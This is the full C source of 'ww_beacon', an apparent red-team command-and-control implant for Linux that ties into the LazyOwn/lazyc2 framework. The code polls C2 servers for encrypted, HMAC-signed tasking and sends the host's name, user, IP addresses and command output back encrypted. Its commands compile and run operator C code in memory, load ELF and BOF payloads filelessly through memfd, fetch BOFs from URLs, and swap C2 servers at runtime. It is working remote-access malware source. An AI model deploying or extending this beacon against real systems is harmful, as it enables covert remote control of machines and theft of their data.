/*
 * ww_beacon - WhiteWraith C beacon.
 *
 * The Linux/C cousin of ShadowWraith: operator tasking is compiled in memory
 * (miniGCC -> ld -> CVM) and executed on a resident CVM host, with ELF and BOF
 * loading as alternative payload kinds. C2 is lazyc2-compatible:
 *   poll  GET  <c2>/command/<id>   (X-Signature: HMAC-SHA256(rat_key, body))
 *   report POST <c2>/command/<id>  (body: base64(IV || AES-256-CFB(json)))
 * Optional C2-specific XOR layer on the plaintext (--xor-key).
 */
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include <arpa/inet.h>
#include <ifaddrs.h>
#include <netinet/in.h>
#include <pwd.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "cvm.h"
#ifdef CVM_JIT
#include "cvm_jit.h"
#endif
#include "ww_crypto.h"
#include "ww_http.h"
#include "ww_io.h"
#include "ww_loader.h"
#include "ww_pipeline.h"
#include "ww_slot.h"

#define WW_MAX_C2 8
#define WW_MAX_SETTINGS 32
#define WW_OUT_MAX (256 * 1024)

struct c2_entry {
    char url[512];
};

struct ww_settings {
    char key[64];
    char value[256];
};

static struct {
    struct c2_entry c2[WW_MAX_C2];
    int nc2;
    int active;
    char client_id[128];
    uint8_t key[32];
    char rat_key[256];
    int have_rat;
    int sleep_s;
    double jitter;
    int once;
    const char *minigcc;
    const char *ld;
    uint8_t xor_key[64];
    size_t xor_len;
    int verify_tls;
} g_cfg;

static struct ww_slot g_slots[WW_MAX_SLOTS];
static struct ww_settings g_settings[WW_MAX_SETTINGS];
static int g_nsettings;
static volatile sig_atomic_t g_stop;

static void on_signal(int sig)
{
    (void)sig;
    g_stop = 1;
}

static unsigned long long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (unsigned long long)ts.tv_sec * 1000ull + (unsigned long long)ts.tv_nsec / 1000000ull;
}

static void sleep_jitter(void)
{
    double base = (double)g_cfg.sleep_s * 1000.0;
    double delta = base * g_cfg.jitter;
    double ms = base + ((double)rand() / (double)RAND_MAX) * 2.0 * delta - delta;
    struct timespec ts;
    if (ms < 0)
        ms = 0;
    ts.tv_sec = (time_t)(ms / 1000.0);
    ts.tv_nsec = (long)((ms - (double)ts.tv_sec * 1000.0) * 1000000.0);
    nanosleep(&ts, NULL);
}

static void xor_apply(uint8_t *buf, size_t len)
{
    ww_xor_apply(buf, len, g_cfg.xor_key, g_cfg.xor_len);
}

/* ---------- C2 ---------- */

static int c2_poll(char **cmd_out)
{
    *cmd_out = NULL;
    for (int i = 0; i < g_cfg.nc2; i++) {
        int idx = (g_cfg.active + i) % g_cfg.nc2;
        struct ww_http_resp resp;
        char url[640];
        snprintf(url, sizeof(url), "%s/command/%s", g_cfg.c2[idx].url, g_cfg.client_id);
        if (ww_http_request(url, "GET", NULL, 0, g_cfg.have_rat ? g_cfg.rat_key : NULL,
                            g_cfg.verify_tls, &resp) != 0)
            continue;
        g_cfg.active = idx;
        if (resp.status != 200)
            printf("c2 status=%d\n", resp.status);
        if (resp.status == 200 && resp.len) {
            char *b64 = malloc(resp.len + 1);
            uint8_t *plain;
            size_t plen = 0;
            if (!b64) {
                free(resp.body);
                return -1;
            }
            memcpy(b64, resp.body, resp.len);
            b64[resp.len] = 0;
            plain = ww_envelope_decrypt(g_cfg.key, b64, &plen);
            free(b64);
            free(resp.body);
            if (!plain)
                return -1;
            xor_apply(plain, plen);
            plain[plen] = 0;
            *cmd_out = (char *)plain;
            return 1;
        }
        free(resp.body);
        return 0;
    }
    return -1;
}

static char *local_ips(void)
{
    struct ifaddrs *ifa, *p;
    char *out = calloc(1, 1024);
    size_t used = 0;
    if (!out)
        return NULL;
    if (getifaddrs(&ifa) == 0) {
        for (p = ifa; p; p = p->ifa_next) {
            char ip[64] = "";
            if (!p->ifa_addr || p->ifa_addr->sa_family != AF_INET)
                continue;
            inet_ntop(AF_INET, &((struct sockaddr_in *)p->ifa_addr)->sin_addr, ip, sizeof(ip));
            int n;
            size_t left;
            if (!strcmp(ip, "127.0.0.1"))
                continue;
            left = 1024 - used;
            n = snprintf(out + used, left, "%s%s", used ? "," : "", ip);
            if (n < 0 || (size_t)n >= left)
                break;
            used += (size_t)n;
        }
        freeifaddrs(ifa);
    }
    return out;
}

static int c2_report(const char *command, const char *output, const char *status)
{
    char hostname[256] = "";
    char user[128] = "";
    char esc_cmd[512], esc_out[4096], esc_status[32];
    char *ips = local_ips();
    struct passwd *pw = getpwuid(getuid());
    char *json;
    char *enc;
    int rc = -1;
    gethostname(hostname, sizeof(hostname) - 1);
    if (pw)
        snprintf(user, sizeof(user), "%s", pw->pw_name);
    ww_json_escape(command, esc_cmd, sizeof(esc_cmd));
    ww_json_escape(output ? output : "", esc_out, sizeof(esc_out));
    ww_json_escape(status, esc_status, sizeof(esc_status));
    json = malloc(WW_OUT_MAX + 8192);
    if (!json) {
        free(ips);
        return -1;
    }
    snprintf(json, WW_OUT_MAX + 8192,
             "{\"client\":\"%s\",\"command\":\"%s\",\"output\":\"%s\",\"status\":\"%s\","
             "\"pid\":%d,\"hostname\":\"%s\",\"ips\":\"%s\",\"user\":\"%s\","
             "\"discovered_ips\":\"\",\"result_portscan\":\"\",\"result_pwd\":\"\"}",
             g_cfg.client_id, esc_cmd, esc_out, esc_status, (int)getpid(), hostname,
             ips ? ips : "", user);
    free(ips);
    {
        size_t jlen = strlen(json);
        xor_apply((uint8_t *)json, jlen);
        enc = ww_envelope_encrypt(g_cfg.key, (const uint8_t *)json, jlen);
    }
    if (!enc) {
        free(json);
        return -1;
    }
    for (int i = 0; i < g_cfg.nc2; i++) {
        int idx = (g_cfg.active + i) % g_cfg.nc2;
        struct ww_http_resp resp;
        char url[640];
        snprintf(url, sizeof(url), "%s/command/%s", g_cfg.c2[idx].url, g_cfg.client_id);
        if (ww_http_request(url, "POST", (const uint8_t *)enc, strlen(enc),
                            g_cfg.have_rat ? g_cfg.rat_key : NULL, g_cfg.verify_tls,
                            &resp) == 0) {
            if (resp.status < 200 || resp.status >= 300)
                printf("report status=%d\n", resp.status);
            if (resp.status >= 200 && resp.status < 300) {
                g_cfg.active = idx;
                rc = 0;
                free(resp.body);
                break;
            }
            free(resp.body);
        }
    }
    free(enc);
    free(json);
    return rc;
}

/* ---------- operations ---------- */

struct outbuf {
    char *data;
    size_t len;
    size_t cap;
};

static void out_printf(struct outbuf *o, const char *fmt, ...)
{
    va_list ap;
    int n;
    if (!o->data) {
        o->cap = WW_OUT_MAX;
        o->data = malloc(o->cap);
        if (!o->data)
            return;
        o->len = 0;
        o->data[0] = 0;
    }
    va_start(ap, fmt);
    n = vsnprintf(o->data + o->len, o->cap - o->len, fmt, ap);
    va_end(ap);
    if (n > 0)
        o->len += ((size_t)n < o->cap - o->len) ? (size_t)n : o->cap - o->len - 1;
}

static int compile_source(const uint8_t *src, size_t len, uint8_t **cvm_out, size_t *cvm_len)
{
    struct ww_compile comp;
    int rc = ww_pipeline_compile(src, len, g_cfg.minigcc, g_cfg.ld, &comp);
    if (rc) {
        *cvm_out = NULL;
        return rc;
    }
    *cvm_out = comp.cvm;
    *cvm_len = comp.cvm_len;
    comp.cvm = NULL;
    ww_compile_free(&comp);
    return 0;
}

static int op_execute(const uint8_t *src, size_t len, struct outbuf *o)
{
    uint8_t *cvm = NULL;
    size_t cvm_len = 0;
    int64_t ret = 0;
    char err[256] = "";
    int rc = compile_source(src, len, &cvm, &cvm_len);
    if (rc) {
        out_printf(o, "compile failed rc=%d", rc);
        return -1;
    }
    rc = ww_slot_load(g_slots, WW_MAX_SLOTS, "__exec", cvm, cvm_len, err, sizeof(err));
    memset(cvm, 0, cvm_len);
    free(cvm);
    if (rc) {
        out_printf(o, "load failed: %s", err);
        return -1;
    }
    rc = ww_slot_call(g_slots, WW_MAX_SLOTS, "__exec", "entry", 0, NULL, &ret, err, sizeof(err));
    ww_slot_drop(g_slots, WW_MAX_SLOTS, "__exec");
    if (rc) {
        out_printf(o, "exec failed: %s", err);
        return -1;
    }
    out_printf(o, "executed ret=%lld", (long long)ret);
    return 0;
}

static int op_load(const char *slot, const uint8_t *src, size_t len, struct outbuf *o)
{
    uint8_t *cvm = NULL;
    size_t cvm_len = 0;
    char err[256] = "";
    int rc = compile_source(src, len, &cvm, &cvm_len);
    if (rc) {
        out_printf(o, "compile failed rc=%d", rc);
        return -1;
    }
    rc = ww_slot_load(g_slots, WW_MAX_SLOTS, slot, cvm, cvm_len, err, sizeof(err));
    memset(cvm, 0, cvm_len);
    free(cvm);
    if (rc) {
        out_printf(o, "load failed: %s", err);
        return -1;
    }
    out_printf(o, "module %s resident", slot);
    return 0;
}

static void capture_output(FILE *cap, struct outbuf *o)
{
    char buf[1024];
    size_t n;
    if (!cap)
        return;
    rewind(cap);
    while ((n = fread(buf, 1, sizeof(buf) - 1, cap)) > 0) {
        buf[n] = 0;
        out_printf(o, "%s", buf);
    }
    fclose(cap);
}

static int op_bof(const uint8_t *data, size_t len, struct outbuf *o)
{
    int fd = ww_memfd_new("ww-bof");
    pid_t pid;
    int st = 0;
    FILE *cap;
    if (fd < 0 || ww_write_all(fd, data, len) != 0) {
        if (fd >= 0)
            close(fd);
        out_printf(o, "bof staging failed");
        return -1;
    }
    cap = tmpfile();
    printf("bof memfd=/proc/self/fd/%d\n", fd);
    pid = fork();
    if (pid == 0) {
        struct ww_bof_ctx ctx;
        char path[64];
        char *argv[2];
        int rc;
        if (cap) {
            dup2(fileno(cap), 1);
            dup2(fileno(cap), 2);
        }
        snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);
        rc = ww_bof_load_file(path, &ctx);
        if (rc < 0)
            _exit(3);
        argv[0] = (char *)"bof";
        argv[1] = NULL;
        rc = ww_bof_invoke(&ctx, 1, argv);
        ww_bof_release(&ctx);
        _exit(rc & 0xff);
    }
    close(fd);
    if (pid < 0) {
        if (cap)
            fclose(cap);
        out_printf(o, "bof fork failed");
        return -1;
    }
    waitpid(pid, &st, 0);
    capture_output(cap, o);
    if (WIFEXITED(st) && WEXITSTATUS(st) == 0) {
        out_printf(o, "bof ok");
        return 0;
    }
    out_printf(o, "bof failed (%s %d)", WIFEXITED(st) ? "exit" : "signal",
               WIFEXITED(st) ? WEXITSTATUS(st) : WTERMSIG(st));
    return -1;
}

static int op_elf(const uint8_t *data, size_t len, struct outbuf *o)
{
    int fd = ww_memfd_new("ww-elf");
    pid_t pid;
    int st = 0;
    FILE *cap;
    if (fd < 0 || ww_write_all(fd, data, len) != 0) {
        if (fd >= 0)
            close(fd);
        out_printf(o, "elf staging failed");
        return -1;
    }
    cap = tmpfile();
    pid = fork();
    if (pid == 0) {
        uintptr_t entry = 0, sp = 0;
        if (cap) {
            dup2(fileno(cap), 1);
            dup2(fileno(cap), 2);
        }
        if (ww_elf_load(fd, &entry, &sp) < 0)
            _exit(3);
        ww_elf_jump(entry, sp);
    }
    close(fd);
    if (pid < 0) {
        if (cap)
            fclose(cap);
        out_printf(o, "elf fork failed");
        return -1;
    }
    waitpid(pid, &st, 0);
    capture_output(cap, o);
    if (WIFEXITED(st) && WEXITSTATUS(st) == 0) {
        out_printf(o, "elf ok");
        return 0;
    }
    out_printf(o, "elf failed (%s %d)", WIFEXITED(st) ? "exit" : "signal",
               WIFEXITED(st) ? WEXITSTATUS(st) : WTERMSIG(st));
    return -1;
}

static const char *setting_get(const char *key)
{
    for (int i = 0; i < g_nsettings; i++)
        if (!strcmp(g_settings[i].key, key))
            return g_settings[i].value;
    return NULL;
}

static void setting_set(const char *key, const char *value)
{
    for (int i = 0; i < g_nsettings; i++)
        if (!strcmp(g_settings[i].key, key)) {
            snprintf(g_settings[i].value, sizeof(g_settings[i].value), "%s", value);
            return;
        }
    if (g_nsettings < WW_MAX_SETTINGS) {
        snprintf(g_settings[g_nsettings].key, sizeof(g_settings[0].key), "%s", key);
        snprintf(g_settings[g_nsettings].value, sizeof(g_settings[0].value), "%s", value);
        g_nsettings++;
    }
}

static int c2_add(const char *url)
{
    if (g_cfg.nc2 >= WW_MAX_C2)
        return -1;
    snprintf(g_cfg.c2[g_cfg.nc2].url, sizeof(g_cfg.c2[0].url), "%s", url);
    g_cfg.nc2++;
    return 0;
}

static int dispatch(const char *cmd, struct outbuf *o)
{
    char *line = strdup(cmd);
    char *op, *a1, *a2, *save = NULL;
    int rc = 0;
    if (!line)
        return -1;
    op = strtok_r(line, " ", &save);
    a1 = strtok_r(NULL, " ", &save);
    a2 = strtok_r(NULL, "", &save);
    if (!op) {
        rc = 0;
    } else if (!strcmp(op, "execute") && a1) {
        size_t len = 0;
        uint8_t *src = ww_hex_decode(a1, &len);
        if (!src)
            out_printf(o, "bad hex");
        else {
            rc = op_execute(src, len, o);
            memset(src, 0, len);
            free(src);
        }
    } else if (!strcmp(op, "load") && a1 && a2) {
        size_t len = 0;
        uint8_t *src = ww_hex_decode(a2, &len);
        if (!src)
            out_printf(o, "bad hex");
        else {
            rc = op_load(a1, src, len, o);
            memset(src, 0, len);
            free(src);
        }
    } else if (!strcmp(op, "call") && a1 && a2) {
        char *sp2 = NULL;
        uint64_t vals[16];
        int nargs = 0;
        int64_t ret = 0;
        char err[256] = "";
        char *tok;
        char *fn = strtok_r(a2, " ", &sp2);
        while ((tok = strtok_r(NULL, " ", &sp2)) && nargs < 16)
            vals[nargs++] = strtoull(tok, NULL, 0);
        if (!fn || ww_slot_call(g_slots, WW_MAX_SLOTS, a1, fn, nargs, vals, &ret, err, sizeof(err))) {
            out_printf(o, "call failed: %s", err);
            rc = -1;
        } else {
            out_printf(o, "call %s ret=%lld", fn, (long long)ret);
        }
    } else if (!strcmp(op, "list")) {
        FILE *tmp = tmpfile();
        if (tmp) {
            char buf[4096];
            size_t n;
            ww_slot_list(g_slots, WW_MAX_SLOTS, tmp);
            rewind(tmp);
            while ((n = fread(buf, 1, sizeof(buf) - 1, tmp)) > 0) {
                buf[n] = 0;
                out_printf(o, "%s", buf);
            }
            fclose(tmp);
        }
    } else if (!strcmp(op, "unload") && a1) {
        if (ww_slot_drop(g_slots, WW_MAX_SLOTS, a1) == 0)
            out_printf(o, "unloaded %s", a1);
        else {
            out_printf(o, "no slot %s", a1);
            rc = -1;
        }
    } else if (!strcmp(op, "interval") && a1) {
        int v = atoi(a1);
        if (v > 0) {
            g_cfg.sleep_s = v;
            out_printf(o, "interval=%d", v);
        } else {
            out_printf(o, "bad interval");
            rc = -1;
        }
    } else if (!strcmp(op, "id")) {
        out_printf(o, "id=%s pid=%d", g_cfg.client_id, (int)getpid());
    } else if (!strcmp(op, "whoami")) {
        struct passwd *pw = getpwuid(getuid());
        out_printf(o, "%s", pw ? pw->pw_name : "?");
    } else if (!strcmp(op, "hostname")) {
        char h[256] = "";
        gethostname(h, sizeof(h) - 1);
        out_printf(o, "%s", h);
    } else if (!strcmp(op, "settings")) {
        if (a1 && !strcmp(a1, "get") && a2) {
            const char *v = setting_get(a2);
            out_printf(o, "%s=%s", a2, v ? v : "");
        } else if (a1 && !strcmp(a1, "set") && a2) {
            char *sp3 = NULL;
            char *k = strtok_r(a2, " ", &sp3);
            char *val = strtok_r(NULL, "", &sp3);
            setting_set(k ? k : "", val ? val : "");
            out_printf(o, "set %s", k ? k : "");
        } else {
            for (int i = 0; i < g_nsettings; i++)
                out_printf(o, "%s=%s\\n", g_settings[i].key, g_settings[i].value);
            out_printf(o, "ok");
        }
    } else if (!strcmp(op, "cleanup")) {
        ww_slot_destroy_all(g_slots, WW_MAX_SLOTS);
        g_nsettings = 0;
        out_printf(o, "cleaned");
    } else if (!strcmp(op, "register")) {
        out_printf(o, "registered %s", g_cfg.client_id);
    } else if (!strcmp(op, "stop") || !strcmp(op, "exit")) {
        g_stop = 1;
        out_printf(o, "stopping");
    } else if (!strcmp(op, "persist")) {
        out_printf(o, "persistence not supported (non-goal); nothing removed");
    } else if (!strcmp(op, "c2")) {
        if (!a1 || !strcmp(a1, "list")) {
            for (int i = 0; i < g_cfg.nc2; i++)
                out_printf(o, "%s%s", i ? " " : "", g_cfg.c2[i].url);
            if (!g_cfg.nc2)
                out_printf(o, "(none)");
        } else if (!strcmp(a1, "add") && a2) {
            if (c2_add(a2) == 0)
                out_printf(o, "added %s", a2);
            else {
                out_printf(o, "c2 list full");
                rc = -1;
            }
        } else if (!strcmp(a1, "remove") && a2) {
            int found = 0;
            for (int i = 0; i < g_cfg.nc2; i++)
                if (!strcmp(g_cfg.c2[i].url, a2)) {
                    memmove(&g_cfg.c2[i], &g_cfg.c2[i + 1],
                            (size_t)(g_cfg.nc2 - i - 1) * sizeof(g_cfg.c2[0]));
                    g_cfg.nc2--;
                    found = 1;
                    break;
                }
            out_printf(o, found ? "removed" : "not found");
            rc = found ? 0 : -1;
        } else {
            out_printf(o, "c2 list|add <url>|remove <url>");
            rc = -1;
        }
    } else if (!strcmp(op, "bof") && a1) {
        uint8_t *data = NULL;
        size_t len = 0;
        if (!strncmp(a1, "http://", 7) || !strncmp(a1, "https://", 8)) {
            struct ww_http_resp resp;
            if (ww_http_request(a1, "GET", NULL, 0, NULL, g_cfg.verify_tls, &resp) == 0 &&
                resp.status == 200) {
                data = resp.body;
                len = resp.len;
            } else {
                out_printf(o, "download failed");
                rc = -1;
            }
        } else {
            data = ww_hex_decode(a1, &len);
            if (!data)
                out_printf(o, "bad hex");
        }
        if (data) {
            rc = op_bof(data, len, o);
            memset(data, 0, len);
            free(data);
        }
    } else if (!strcmp(op, "elf") && a1) {
        size_t len = 0;
        uint8_t *data = ww_hex_decode(a1, &len);
        if (!data)
            out_printf(o, "bad hex");
        else {
            rc = op_elf(data, len, o);
            memset(data, 0, len);
            free(data);
        }
    } else {
        out_printf(o, "unknown command: %s", op);
        rc = -1;
    }
    free(line);
    return rc;
}

static void usage(const char *argv0)
{
    fprintf(stderr,
            "usage: %s --c2 URL [--c2 URL...] --client-id ID --key FILE\n"
            "          [--rat-key K] [--sleep N] [--jitter F] [--once]\n"
            "          [--minigcc P] [--ld P] [--xor-key HEX] [--verify-tls]\n",
            argv0);
}

int main(int argc, char **argv)
{
    const char *keyfile = NULL;
    const char *xor_hex = NULL;

    memset(&g_cfg, 0, sizeof(g_cfg));
    g_cfg.sleep_s = 5;
    g_cfg.jitter = 0.2;
    g_cfg.minigcc = getenv("WW_MINIGCC");
    g_cfg.ld = getenv("WW_LD");
    srand((unsigned)(now_ms() ^ (unsigned)getpid()));
    for (int i = 1; i < argc; i++) {
        const char *flag = argv[i];
        const char *val = i + 1 < argc ? argv[i + 1] : NULL;
        if (!strcmp(flag, "--once")) {
            g_cfg.once = 1;
            continue;
        }
        if (!strcmp(flag, "--verify-tls")) {
            g_cfg.verify_tls = 1;
            continue;
        }
        if (!val) {
            fprintf(stderr, "ww_beacon: %s needs a value\n", flag);
            usage(argv[0]);
            return 2;
        }
        if (!strcmp(flag, "--c2")) {
            if (c2_add(val) != 0) {
                fprintf(stderr, "ww_beacon: too many C2 entries\n");
                return 2;
            }
            i++;
        } else if (!strcmp(flag, "--client-id")) {
            snprintf(g_cfg.client_id, sizeof(g_cfg.client_id), "%s", val);
            i++;
        } else if (!strcmp(flag, "--key")) {
            keyfile = val;
            i++;
        } else if (!strcmp(flag, "--rat-key")) {
            snprintf(g_cfg.rat_key, sizeof(g_cfg.rat_key), "%s", val);
            g_cfg.have_rat = 1;
            i++;
        } else if (!strcmp(flag, "--sleep")) {
            g_cfg.sleep_s = atoi(val);
            i++;
        } else if (!strcmp(flag, "--jitter")) {
            g_cfg.jitter = atof(val);
            i++;
        } else if (!strcmp(flag, "--minigcc")) {
            g_cfg.minigcc = val;
            i++;
        } else if (!strcmp(flag, "--ld")) {
            g_cfg.ld = val;
            i++;
        } else if (!strcmp(flag, "--xor-key")) {
            xor_hex = val;
            i++;
        } else {
            fprintf(stderr, "ww_beacon: unknown option %s\n", flag);
            usage(argv[0]);
            return 2;
        }
    }
    if (!g_cfg.nc2 || !g_cfg.client_id[0] || !keyfile) {
        usage(argv[0]);
        return 2;
    }
    if (!g_cfg.minigcc)
        g_cfg.minigcc = "build/bin/minigcc";
    if (!g_cfg.ld)
        g_cfg.ld = "build/bin/ld";
    if (ww_key_load(keyfile, g_cfg.key) != 0) {
        fprintf(stderr, "ww_beacon: invalid key file (32 raw bytes or 64 hex)\n");
        return 2;
    }
    if (g_cfg.have_rat) {
        char resolved[256];
        if (ww_rat_key_resolve(g_cfg.rat_key, keyfile, resolved, sizeof(resolved)) != 0) {
            fprintf(stderr,
                    "ww_beacon: cannot resolve rat key (vault keyring is LazyOwn-side); "
                    "use: bin/ww cbeacon ... --rat-key @payload.json\n");
            return 2;
        }
        snprintf(g_cfg.rat_key, sizeof(g_cfg.rat_key), "%s", resolved);
        memset(resolved, 0, sizeof(resolved));
    }
    if (xor_hex) {
        size_t n = strlen(xor_hex) / 2;
        if (n > sizeof(g_cfg.xor_key))
            n = sizeof(g_cfg.xor_key);
        for (size_t i = 0; i < n; i++) {
            int hi = 0, lo = 0;
            char tmp[3] = {xor_hex[i * 2], xor_hex[i * 2 + 1], 0};
            if (sscanf(tmp, "%2x", &hi) != 1)
                return 2;
            lo = hi;
            g_cfg.xor_key[i] = (uint8_t)lo;
        }
        g_cfg.xor_len = n;
    }
    signal(SIGINT, on_signal);
    signal(SIGTERM, on_signal);
    signal(SIGPIPE, SIG_IGN);

    c2_report("register", "client registered", "ok");
    while (!g_stop) {
        char *cmd = NULL;
        int rc = c2_poll(&cmd);
        if (rc == 1 && cmd) {
            struct outbuf o = {0};
            int drc = dispatch(cmd, &o);
            c2_report(cmd, o.data ? o.data : "", drc == 0 ? "ok" : "error");
            printf("ok=%s %s\n", drc == 0 ? "True" : "False", o.data ? o.data : "");
            fflush(stdout);
            free(o.data);
            memset(cmd, 0, strlen(cmd));
            free(cmd);
        } else if (rc < 0 && g_cfg.once) {
            fprintf(stderr, "ww_beacon: no C2 reachable\n");
            return 1;
        }
        if (g_cfg.once)
            break;
        if (!g_stop)
            sleep_jitter();
    }
    ww_slot_destroy_all(g_slots, WW_MAX_SLOTS);
    return 0;
}
